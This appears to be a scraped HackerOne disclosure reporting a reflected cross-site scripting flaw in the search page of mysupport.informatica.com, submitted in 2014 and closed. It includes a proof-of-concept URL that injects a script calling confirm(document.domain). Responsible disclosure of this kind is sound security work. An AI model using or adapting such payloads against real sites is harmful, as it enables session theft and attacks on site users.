---
title: "[mysupport.informatica.com] - reflected XSS"
type: raw-vuln-report
source: hackerone
program: informatica
platform_id: "39069"
url: https://hackerone.com/reports/39069
severity: high
state: closed
published: 2023-10-05
submitted: 2014-12-11
fetched_at: 2026-11-04
immutable: true
---

# [mysupport.informatica.com] - reflected XSS

## Report Details
- **Report ID**: 39069
- **URL**: https://hackerone.com/reports/39069
- **State**: Closed
- **Severity**: high
- **Submitted**: 2014-12-11T17:36:08.264Z
- **Disclosed**: 2023-10-05T04:59:07.705Z

## Reporter
- **Username**: mtk0308
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: informatica

## Vulnerability Information
mysupport.informatica.com has reflected XSS vulnerability.

I used browser is Firefox 34.0.5
PoC:
https://mysupport.informatica.com/search.jspa?q=zzz%3C%2Fscript%3E%3Cscript%3Econfirm%28document.domain%29%3B%3C%2Fscript%3E

thanks

## Attachments
- __________2014-12-12_2.33.19.png
